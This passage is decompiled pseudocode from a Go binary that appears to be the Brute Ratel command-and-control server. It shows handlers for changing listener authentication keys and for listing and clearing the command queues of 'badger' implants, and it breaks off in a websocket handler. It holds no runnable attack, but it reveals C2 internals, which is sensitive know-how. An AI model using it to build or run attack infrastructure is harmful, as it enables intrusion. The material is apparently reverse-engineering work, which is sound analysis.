  __int128 v83; // [rsp+E0h] [rbp-78h] BYREF
  _QWORD v84[13]; // [rsp+F0h] [rbp-68h] BYREF
  __int64 v85; // [rsp+160h] [rbp+8h]
  __int64 v86; // [rsp+168h] [rbp+10h]
  __int64 v87; // [rsp+168h] [rbp+10h]
  __int64 v88; // [rsp+170h] [rbp+18h]
  __int64 v89; // [rsp+170h] [rbp+18h]
  __int64 v90; // [rsp+178h] [rbp+20h]
  __int64 v91; // [rsp+180h] [rbp+28h]
  `struct { F uintptr; .autotmp_40 string }` *`p_struct { F uintptr; .autotmp_40 string }`; // 0:rax.8
  __QWORD__BYTE v93; // 0:kr00_16.16
  __QWORD__BYTE v94; // 0:kr10_16.16
  __QWORD__BYTE v95; // 0:kr20_16.16
  __QWORD__BYTE v96; // 0:kr30_16.16
  _2__QWORDs v97; // 0:kr40_16.16
  __QWORD__BYTE v98; // 0:kr50_16.16
  _2__QWORDs v99; // 0:kr60_16.16
  _2__QWORDs v100; // 0:kr70_16.16

  while ( (unsigned __int64)&v73 <= *(_QWORD *)(v5 + 16) )
  {
    v85 = a1;
    v87 = a2;
    v89 = a3;
    v90 = a4;
    v91 = a5;
    runtime.morestack_noctxt();
    a1 = v85;
    a2 = v87;
    a3 = v89;
    a4 = v90;
    a5 = v91;
  }
  v88 = a3;
  v86 = a2;
  v82 = a4;
  v81 = a5;
  v67 = a1;
  v70 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v70, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v70, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v80 = runtime.convT64(v67);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v70, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v80;
    *v12 = (void *)v80;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v80;
  }
  v10[1] = v11;
  v93 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v81, &unk_84C102, 3);
  if ( v93._1 != 0 )
  {
    v78 = runtime.makemap_small(v93._0);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    memset(v84, 0, 96);
    v13 = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59100, v84);
    while ( v84[0] != 0 )
    {
      if ( *(RTYPE **)v84[1] != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(*(_QWORD *)v84[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      v69 = *(_QWORD *)v84[0];
      v61 = *(_QWORD *)(v84[0] + 8LL);
      v44 = (__int64 *)runtime.mapaccess1_faststr(
                         &`RTYPE_map[string]interface {}`,
                         *(_QWORD *)(v84[1] + 8LL),
                         "c2_authkeys",
                         11);
      v66 = *v44;
      v79 = (void *)v44[1];
      v45 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v78, v69, v61);
      *v45 = v66;
      if ( dword_B89DB0 != 0 )
      {
        v47 = runtime.gcWriteBarrier2();
        v46 = v79;
        *v47 = v79;
        v47[1] = (void *)v45[1];
      }
      else
      {
        v46 = v79;
      }
      v45[1] = v46;
      v13 = runtime.mapiternext(v84);
    }
    v48 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v48 != 0 )
      v13 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v48);
    v72 = runtime.makemap_small(v13);
    v49 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v72, "access", 6);
    *v49 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v50 = (void *)v49[1];
      *runtime.gcWriteBarrier1() = v50;
    }
    v49[1] = &unk_B2D6C8;
    v51 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v72, "status", 6);
    *v51 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v52 = (void *)v51[1];
      *runtime.gcWriteBarrier1() = v52;
    }
    v51[1] = &unk_B2D6C8;
    v80 = runtime.convT64(v67);
    v53 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v72, "task", 4);
    *v53 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v55 = runtime.gcWriteBarrier2();
      v54 = v80;
      *v55 = (void *)v80;
      v55[1] = (void *)v53[1];
    }
    else
    {
      v54 = v80;
    }
    v53[1] = v54;
    v56 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v72, "auth", 4);
    *v56 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v58 = runtime.gcWriteBarrier2();
      v57 = v78;
      *v58 = (void *)v78;
      v58[1] = (void *)v56[1];
    }
    else
    {
      v57 = v78;
    }
    v56[1] = v57;
    v18 = v72;
  }
  else
  {
    v94 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v81, &unk_84C138, 3);
    if ( v94._1 != 0 )
    {
      if ( *(RTYPE **)v94._0 == &`RTYPE_map[string]interface {}` )
        v14 = *(_QWORD *)(v94._0 + 8LL);
      else
        v14 = 0;
      if ( *(RTYPE **)v94._0 == &`RTYPE_map[string]interface {}` )
      {
        v73 = v14;
        v95 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v14, "listener", 8);
        v15 = *(RTYPE **)v95._0;
        if ( v95._1 != 0 )
        {
          v76 = *(_QWORD **)(v95._0 + 8LL);
          v64 = v15;
          v96 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v73, "pass", 4);
          if ( v96._1 != 0 )
          {
            v63 = *(_QWORD *)v96._0;
            v75 = *(_QWORD *)(v96._0 + 8LL);
            if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
              `sync.(*Mutex).lockSlow`(&stru_B898E8);
            memset(v84, 0, 96);
            runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59100, v84);
            v16 = v64;
            v17 = v76;
            while ( v84[0] != 0 )
            {
              if ( v16 != &RTYPE_string )
                runtime.panicdottypeE(v16, &RTYPE_string, &`RTYPE_interface {}`);
              v20 = *(_QWORD *)(v84[0] + 8LL);
              if ( v17[1] == v20 )
              {
                v60 = *(RTYPE **)v84[1];
                v68 = *(_QWORD *)(v84[1] + 8LL);
                if ( (unsigned __int8)runtime.memequal(*(_QWORD *)v84[0], *v17, v20) != 0 )
                {
                  v97 = main.interface2slice(v63, v75);
                  v22 = runtime.convTslice(v97._0, v97._1, v21);
                  if ( v60 != &`RTYPE_map[string]interface {}` )
                    runtime.panicdottypeE(v60, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
                  v80 = v22;
                  v23 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v68, "c2_authkeys", 11);
                  *v23 = &`RTYPE_[]string`;
                  if ( dword_B89DB0 != 0 )
                  {
                    v25 = runtime.gcWriteBarrier2();
                    v24 = v80;
                    *v25 = (void *)v80;
                    v25[1] = (void *)v23[1];
                  }
                  else
                  {
                    v24 = v80;
                  }
                  v23[1] = v24;
                }
              }
              runtime.mapiternext(v84);
              v16 = v64;
              v17 = v76;
            }
            if ( v16 != &RTYPE_string )
              runtime.panicdottypeE(v16, &RTYPE_string, &`RTYPE_interface {}`);
            v77 = *v17;
            v65 = v17[1];
            v98 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v77, v65);
            v59 = (RTYPE **)v98._0;
            v26 = *(RTYPE **)v98._0;
            if ( v98._1 != 0 )
            {
              v74 = *(RTYPE **)(v98._0 + 8LL);
              v62 = v26;
              v99 = main.interface2slice(v63, v75);
              if ( v99._1 == 0 )
                runtime.panicIndex(0, 0, 0);
              v27 = runtime.convTstring(*(_QWORD *)v99._0, *(_QWORD *)(v99._0 + 8LL));
              if ( v62 != &`RTYPE_map[string]interface {}` )
                runtime.panicdottypeE(v62, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
              v80 = v27;
              v28 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v74, "c2_auth", 7);
              *v28 = &RTYPE_string;
              if ( dword_B89DB0 != 0 )
              {
                v30 = runtime.gcWriteBarrier2();
                v29 = v80;
                *v30 = (void *)v80;
                v30[1] = (void *)v28[1];
              }
              else
              {
                v29 = v80;
              }
              v28[1] = v29;
              v59 = (RTYPE **)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v77, v65);
              *v59 = v62;
              if ( dword_B89DB0 != 0 )
              {
                v32 = runtime.gcWriteBarrier2();
                v31 = v74;
                *v32 = v74;
                v32[1] = v59[1];
              }
              else
              {
                v31 = v74;
              }
              v59[1] = v31;
            }
            v33 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
            if ( (_DWORD)v33 != 0 )
              v59 = (RTYPE **)`sync.(*Mutex).unlockSlow`(&stru_B898E8, v33);
            v71 = runtime.makemap_small(v59);
            v34 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v71, "access", 6);
            *v34 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v35 = (void *)v34[1];
              *runtime.gcWriteBarrier1() = v35;
            }
            v34[1] = &unk_B2D6C8;
            v36 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v71, "status", 6);
            *v36 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v37 = (void *)v36[1];
              *runtime.gcWriteBarrier1() = v37;
            }
            v36[1] = &unk_B2D6C8;
            v80 = runtime.convT64(v67);
            v38 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v71, "task", 4);
            *v38 = &RTYPE_int;
            if ( dword_B89DB0 != 0 )
            {
              v40 = runtime.gcWriteBarrier2();
              v39 = v80;
              *v40 = (void *)v80;
              v40[1] = (void *)v38[1];
            }
            else
            {
              v39 = v80;
            }
            v38[1] = v39;
            v83 = 0;
            v41 = runtime.convTstring(v86, v88);
            *(_QWORD *)&v83 = &RTYPE_string;
            *((_QWORD *)&v83 + 1) = v41;
            v100 = fmt.Sprintf("Listener authentication changed => %s", 37, &v83, 1, 1);
            v79 = (void *)v100._0;
            `p_struct { F uintptr; .autotmp_40 string }` = (`struct { F uintptr; .autotmp_40 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_40 string }`);
            `p_struct { F uintptr; .autotmp_40 string }`->.F = (uintptr)main.br_listener_passwd.func1;
            `p_struct { F uintptr; .autotmp_40 string }`->.autotmp_40.len = v100._1;
            if ( dword_B89DB0 != 0 )
            {
              v43 = runtime.gcWriteBarrier1();
              v42 = (uint8 *)v79;
              *v43 = v79;
            }
            else
            {
              v42 = (uint8 *)v79;
            }
            `p_struct { F uintptr; .autotmp_40 string }`->.autotmp_40.str = v42;
            runtime.newproc(`p_struct { F uintptr; .autotmp_40 string }`);
            v18 = v71;
          }
          else
          {
            v18 = v70;
          }
        }
        else
        {
          v18 = v70;
        }
      }
      else
      {
        v18 = v70;
      }
    }
    else
    {
      v18 = v70;
    }
  }
  return main.write_websocket(v82, v18);
}


/* ---- main.br_listener_passwd.func1  @ ./brute_badger_api.go:2249  ---- */


/* ---- main.br_list_bgr_cmdq  @ ./brute_badger_api.go:2259  ---- */
// main.br_list_bgr_cmdq
__int64 __golang main.br_list_bgr_cmdq(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  __int64 v3; // rax
  __int64 v4; // rcx
  __int64 v5; // rdi
  void **v6; // rax
  void *v7; // rcx
  void **v8; // r11
  __int64 v9; // rbx
  __int64 v10; // rax
  void *v11; // r9
  __int64 v12; // rcx
  __int64 v13; // rdi
  __int64 v14; // rax
  void **v15; // rax
  void *v16; // rcx
  void **v17; // r11
  _QWORD *v18; // rax
  void *v19; // rdx
  _QWORD *v20; // rax
  void *v21; // rcx
  _QWORD *v22; // rax
  __int64 v23; // rdx
  void **v24; // r11
  _QWORD *v25; // rax
  __int64 v26; // rcx
  void **v27; // r11
  char *v29; // rdx
  __int64 v30; // r9
  void **v31; // r10
  __int64 v32; // r11
  _BYTE *v33; // r12
  unsigned __int64 v34; // rdi
  __int64 v35; // rbx
  __int64 v36; // rbx
  void *v37; // rcx
  void *v38; // rbx
  void **v39; // r11
  void **v40; // r11
  void *v41; // [rsp+48h] [rbp-170h]
  void *v42; // [rsp+50h] [rbp-168h]
  __int64 v43; // [rsp+58h] [rbp-160h]
  void *v44; // [rsp+60h] [rbp-158h]
  void *v45; // [rsp+68h] [rbp-150h]
  __int64 v46; // [rsp+70h] [rbp-148h]
  __int64 v47; // [rsp+78h] [rbp-140h]
  __int64 v48; // [rsp+80h] [rbp-138h]
  char v49[8]; // [rsp+88h] [rbp-130h] BYREF
  char v50; // [rsp+90h] [rbp-128h] BYREF
  void **v51; // [rsp+A8h] [rbp-110h]
  char *v52; // [rsp+B0h] [rbp-108h]
  __int64 v53; // [rsp+B8h] [rbp-100h]
  __int64 v54; // [rsp+C0h] [rbp-F8h]
  void *v55; // [rsp+C8h] [rbp-F0h]
  __int64 v56; // [rsp+D0h] [rbp-E8h]
  _BYTE *v57; // [rsp+D8h] [rbp-E0h]
  __int64 v58; // [rsp+E0h] [rbp-D8h]
  __int64 v59; // [rsp+E8h] [rbp-D0h]
  _QWORD v60[12]; // [rsp+F0h] [rbp-C8h] BYREF
  _QWORD v61[13]; // [rsp+150h] [rbp-68h] BYREF
  __int64 v62; // [rsp+1C0h] [rbp+8h]
  __int64 v63; // [rsp+1C8h] [rbp+10h]
  _3__QWORDs v64; // 0:kr00_24.24
  _3__QWORDs v65; // 0:kr28_24.24

  while ( (unsigned __int64)&v50 <= *(_QWORD *)(v2 + 16) )
  {
    v62 = a1;
    v63 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v62;
    a2 = v63;
  }
  v59 = a2;
  v48 = a1;
  v3 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
  if ( (_DWORD)v3 != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v56 = runtime.makemap_small(v3);
  memset(v61, 0, 96);
  runtime.mapiterinit(&`RTYPE_map[string][]string`, qword_B590C0, v61);
  while ( v61[0] != 0 )
  {
    v4 = *(_QWORD *)v61[0];
    v5 = *(_QWORD *)(v61[0] + 8LL);
    v44 = *(void **)(v61[1] + 8LL);
    v45 = *(void **)(v61[1] + 16LL);
    v55 = *(void **)v61[1];
    v6 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]string`, v56, v4, v5);
    v6[1] = v44;
    v6[2] = v45;
    if ( dword_B89DB0 != 0 )
    {
      v8 = runtime.gcWriteBarrier2();
      v7 = v55;
      *v8 = v55;
      v8[1] = *v6;
    }
    else
    {
      v7 = v55;
    }
    *v6 = v7;
    runtime.mapiternext(v61);
  }
  v9 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v9 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v9);
  memset(v61, 0, 96);
  v10 = runtime.mapiterinit(&`RTYPE_map[string][]string`, v56, v61);
  while ( v61[0] != 0 )
  {
    v52 = *(char **)v61[1];
    v11 = *(void **)(v61[1] + 8LL);
    v41 = v11;
    v12 = *(_QWORD *)v61[0];
    v53 = *(_QWORD *)v61[0];
    v13 = *(_QWORD *)(v61[0] + 8LL);
    v43 = v13;
    v42 = *(void **)(v61[1] + 16LL);
    v14 = 0;
    while ( v14 < (__int64)v11 )
    {
      v46 = v14;
      v47 = 16 * v14;
      v64 = runtime.stringtoslicebyte(v49);
      if ( v64._2 < 2u )
        runtime.panicSliceAcap(v64._0, v64._1, 2);
      v57 = (_BYTE *)v64._0;
      v65 = strings.genSplit(*(_QWORD *)&v52[v47], *(_QWORD *)&v52[v47 + 8], &unk_910A68, 1, 0, -1);
      v51 = (void **)v65._0;
      memset(v60, 0, sizeof(v60));
      runtime.mapiterinit(&`RTYPE_map[string][]uint8`, qword_B591D8, v60);
      v29 = v52;
      v30 = v47;
      v31 = v51;
      v32 = v65._1;
      v33 = v57;
      while ( v60[0] != 0 )
      {
        v34 = *(_QWORD *)(v60[1] + 8LL);
        if ( v34 == 0 )
          runtime.panicIndex(0, v60[1], 0);
        v35 = *(_QWORD *)v60[1];
        if ( *v33 == **(_BYTE **)v60[1] )
        {
          if ( v34 <= 1 )
            runtime.panicIndex(1, v35, 1);
          v36 = *(unsigned __int8 *)(v35 + 1);
          if ( v33[1] == (_BYTE)v36 )
          {
            if ( v32 == 0 )
              runtime.panicIndex(0, v36, 0);
            v37 = *(void **)(v60[0] + 8LL);
            v38 = *(void **)v60[0];
            v31[1] = v37;
            if ( dword_B89DB0 != 0 )
            {
              v39 = runtime.gcWriteBarrier2();
              *v39 = v38;
              v39[1] = *v31;
            }
            *v31 = v38;
            *(_QWORD *)&v29[v30 + 8] = v37;
            if ( dword_B89DB0 != 0 )
            {
              v40 = runtime.gcWriteBarrier2();
              *v40 = v38;
              v40[1] = *(void **)&v29[v30];
            }
            *(_QWORD *)&v29[v30] = v38;
          }
        }
        runtime.mapiternext(v60);
        v29 = v52;
        v30 = v47;
        v31 = v51;
        v32 = v65._1;
        v33 = v57;
      }
      v14 = v46 + 1;
      v12 = v53;
      v13 = v43;
      v11 = v41;
    }
    v15 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]string`, v56, v12, v13);
    v15[1] = v41;
    v15[2] = v42;
    if ( dword_B89DB0 != 0 )
    {
      v17 = runtime.gcWriteBarrier2();
      v16 = v52;
      *v17 = v52;
      v17[1] = *v15;
    }
    else
    {
      v16 = v52;
    }
    *v15 = v16;
    v10 = runtime.mapiternext(v61);
  }
  v54 = runtime.makemap_small(v10);
  v18 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, "access", 6);
  *v18 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v19 = (void *)v18[1];
    *runtime.gcWriteBarrier1() = v19;
  }
  v18[1] = &unk_B2D6C8;
  v20 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, "status", 6);
  *v20 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v21 = (void *)v20[1];
    *runtime.gcWriteBarrier1() = v21;
  }
  v20[1] = &unk_B2D6C8;
  v58 = runtime.convT64(v48);
  v22 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, "task", 4);
  *v22 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v24 = runtime.gcWriteBarrier2();
    v23 = v58;
    *v24 = (void *)v58;
    v24[1] = (void *)v22[1];
  }
  else
  {
    v23 = v58;
  }
  v22[1] = v23;
  v25 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, "badger_q", 8);
  *v25 = &`RTYPE_map[string][]string`;
  if ( dword_B89DB0 != 0 )
  {
    v27 = runtime.gcWriteBarrier2();
    v26 = v56;
    *v27 = (void *)v56;
    v27[1] = (void *)v25[1];
  }
  else
  {
    v26 = v56;
  }
  v25[1] = v26;
  return main.write_websocket(v59, v54);
}


/* ---- main.br_clear_bgr_cmdq  @ ./brute_badger_api.go:2288  ---- */
// main.br_clear_bgr_cmdq
__int64 __golang main.br_clear_bgr_cmdq(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  __int64 v13; // rdx
  __int64 *v14; // rdx
  __int64 v15; // r8
  __int64 v16; // rdx
  __int64 v17; // rbx
  _QWORD *v18; // rax
  void *v19; // rcx
  __int64 v21; // [rsp+0h] [rbp-50h]
  __int64 v22; // [rsp+8h] [rbp-48h]
  __int64 v23; // [rsp+10h] [rbp-40h]
  __int64 v24; // [rsp+18h] [rbp-38h]
  __int64 v25; // [rsp+20h] [rbp-30h]
  __int64 v26; // [rsp+28h] [rbp-28h]
  __int64 v27; // [rsp+30h] [rbp-20h]
  _QWORD v28[3]; // [rsp+38h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+50h] [rbp+0h] BYREF
  __int64 v30; // [rsp+58h] [rbp+8h]
  __int64 v31; // [rsp+60h] [rbp+10h]
  __int64 v32; // [rsp+60h] [rbp+10h]
  __int64 v33; // [rsp+68h] [rbp+18h]
  __int64 v34; // [rsp+68h] [rbp+18h]
  __int64 v35; // [rsp+70h] [rbp+20h]
  __int64 v36; // [rsp+78h] [rbp+28h]
  __QWORD__BYTE v37; // 0:kr00_16.16
  __QWORD__BYTE v38; // 0:kr10_16.16
  _2__QWORDs v39; // 0:kr20_16.16

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v5 + 16) )
  {
    v30 = a1;
    v32 = a2;
    v34 = a3;
    v35 = a4;
    v36 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v30;
    a2 = v32;
    a3 = v34;
    a4 = v35;
    a5 = v36;
  }
  v27 = a4;
  v33 = a3;
  v31 = a2;
  v26 = a5;
  v22 = a1;
  v23 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v23, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v23, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v25 = runtime.convT64(v22);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v23, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v25;
    *v12 = (void *)v25;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v25;
  }
  v10[1] = v11;
  v37 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v26, "bgr_rst", 7);
  if ( v37._1 != 0 )
  {
    v13 = *(RTYPE **)v37._0 == &`RTYPE_map[string]interface {}` ? *(_QWORD *)(v37._0 + 8LL) : 0LL;
    if ( *(RTYPE **)v37._0 == &`RTYPE_map[string]interface {}` )
    {
      v38 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v13, "badger", 6);
      if ( v38._1 != 0 )
      {
        if ( *(RTYPE **)v38._0 == &RTYPE_string )
        {
          v14 = *(__int64 **)(v38._0 + 8LL);
          v15 = *v14;
          v16 = v14[1];
        }
        else
        {
          v16 = 0;
          v15 = 0;
        }
        if ( *(RTYPE **)v38._0 == &RTYPE_string )
        {
          v21 = v16;
          v24 = v15;
          if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          {
            `sync.(*Mutex).lockSlow`(&stru_B898E8);
            v16 = v21;
            v15 = v24;
          }
          runtime.mapdelete_faststr(&`RTYPE_map[string][]string`, qword_B590C0, v15, v16);
          v17 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
          if ( (_DWORD)v17 != 0 )
            `sync.(*Mutex).unlockSlow`(&stru_B898E8, v17);
          v18 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v23, "status", 6);
          *v18 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v19 = (void *)v18[1];
            *runtime.gcWriteBarrier1() = v19;
          }
          v18[1] = &unk_B2D6C8;
          v28[0] = &RTYPE_string;
          v28[1] = runtime.convTstring(v31, v33);
          v39 = fmt.Sprintf("[%s] cleared command queue", 26, v28, 1, 1);
          main.badger_logger(v39._0, v39._1, v24, v21, 1);
        }
      }
    }
  }
  return main.write_websocket(v27, v23);
}


/* ---- main.br_ws_handler  @ ./brute_badger_api.go:2313  ---- */
// main.br_ws_handler
__int64 __golang main.br_ws_handler(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5, __int64 a6, _QWORD *a7)
{
  __int64 v7; // r14
  __int64 v8; // rax
  uint8 *v9; // rcx
  void **v10; // r11
  os.File *v11; // rcx
  void **v12; // r11
  __int64 v13; // rax
  __int64 v14; // rax
  uint8 *v15; // rcx
  void **v16; // r11
  __int64 v17; // rax
  bufio.Reader *v18; // rcx
  __int64 v20; // rax
  __int64 v21; // rcx
  __int64 v22; // rbx
  char v23; // di
  RTYPE **v24; // rsi
  __int64 v25; // r8
  __int64 v26; // rax
  uint8 *v27; // rdx
  void **v28; // r11
  __int64 v29; // rcx
  __int64 v30; // kr258_8
  __int64 v31; // rax
  uint8 *v32; // rdx
  __int64 v33; // rcx
  __int64 v34; // kr238_8
  __int64 v35; // rax
  void **v36; // r11
  uint8 *v37; // rax
  unsigned __int32 v38; // edx
  _QWORD **v39; // rax
  __int64 v40; // rbx
  __int64 v41; // rcx
  __int64 v42; // rbx
  __int64 v43; // rax
  void **v44; // r11
  __int64 v45; // rax
  __int64 v46; // rbx
  __int64 v47; // rax
  void **v48; // r11
  __int64 v49; // rax
  __int64 v50; // rbx
  __int64 v51; // rax
  uint8 *v52; // rdx
  void **v53; // r11
  __int64 v54; // rax
  bool v55; // cc
  __int64 v56; // rbx
  uint8 *v57; // rcx
  void **v58; // r11
  uint8 *v59; // rcx
  void **v60; // r11
  __int64 v61; // rax
  __int64 v62; // rbx
  __int64 (__golang **tab)(void *); // rax
  void *data; // rbx
  char v65; // bl
  __int64 (__golang **v66)(void *); // rax
  void *v67; // rbx
  char v68; // [rsp+6Eh] [rbp-1FAh]
  char v69; // [rsp+6Fh] [rbp-1F9h]
  __int64 v70; // [rsp+80h] [rbp-1E8h]
  __int64 v71; // [rsp+80h] [rbp-1E8h]
  __int64 i; // [rsp+90h] [rbp-1D8h] BYREF
  __int64 v73; // [rsp+98h] [rbp-1D0h]
  __int64 v74; // [rsp+A0h] [rbp-1C8h]
  __int64 (__golang **v75)(void *); // [rsp+A8h] [rbp-1C0h]
  __int64 v76; // [rsp+B0h] [rbp-1B8h]
  __int64 v77; // [rsp+B8h] [rbp-1B0h]
  __int64 v78; // [rsp+C0h] [rbp-1A8h]
  char v79[32]; // [rsp+C8h] [rbp-1A0h] BYREF
  bufio.Reader *p_bufio.Reader; // [rsp+E8h] [rbp-180h]
  `*os.File` v81; // [rsp+F0h] [rbp-178h]
  __int64 v82; // [rsp+F8h] [rbp-170h]
  void *v83; // [rsp+100h] [rbp-168h]
  __int64 v84; // [rsp+108h] [rbp-160h]
  __int64 v85; // [rsp+110h] [rbp-158h]
  void *v86; // [rsp+118h] [rbp-150h]
  bufio.Reader *v87; // [rsp+120h] [rbp-148h]
  uint8 *v88; // [rsp+128h] [rbp-140h]
  __int128 v89; // [rsp+130h] [rbp-138h] BYREF
  time.Time v90; // [rsp+140h] [rbp-128h]
  bufio.Reader v91; // [rsp+158h] [rbp-110h] BYREF
  __int64 v92; // [rsp+1B0h] [rbp-B8h]
  _QWORD v93[10]; // [rsp+1B8h] [rbp-B0h] BYREF
  _QWORD v94[12]; // [rsp+208h] [rbp-60h] BYREF
  __int64 v95; // [rsp+270h] [rbp+8h]
  __int64 v96; // [rsp+270h] [rbp+8h]
  __int64 v97; // [rsp+278h] [rbp+10h]
  __int64 v98; // [rsp+278h] [rbp+10h]
  __int64 v99; // [rsp+280h] [rbp+18h]
  __int64 v100; // [rsp+280h] [rbp+18h]
  __int64 v101; // [rsp+288h] [rbp+20h]
  __int64 v102; // [rsp+288h] [rbp+20h]
  int v103; // [rsp+290h] [rbp+28h]
  __int64 v104; // [rsp+290h] [rbp+28h]
  int v105; // [rsp+298h] [rbp+30h]
  __int64 v106; // [rsp+298h] [rbp+30h]
  _QWORD *v107; // [rsp+2A0h] [rbp+38h]
  _QWORD *v108; // [rsp+2A0h] [rbp+38h]
  `struct { F uintptr; .autotmp_114 string }` *v109; // 0:rax.8
  $59F956B9AE086FE29EDD39B92399AAB7 *v110; // 0:rax.8
  `struct { F uintptr; .autotmp_116 string }` *v111; // 0:rax.8
  `struct { F uintptr; .autotmp_117 string }` *v112; // 0:rax.8
  `struct { F uintptr; .autotmp_120 string }` *v113; // 0:rax.8
  `struct { F uintptr; .autotmp_118 string }` *v114; // 0:rax.8
  `struct { F uintptr; .autotmp_121 string }` *v115; // 0:rax.8
  `struct { F uintptr; .autotmp_122 string }` *v116; // 0:rax.8
  string v117; // 0:rdi.16
  string v118; // 0:kr20_16.16
  _2__QWORDs v119; // 0:kr30_16.16
  _2__QWORDs v120; // 0:kr60_16.16
  _2__QWORDs v121; // 0:kr70_16.16
  _2__QWORDs v122; // 0:krA0_16.16
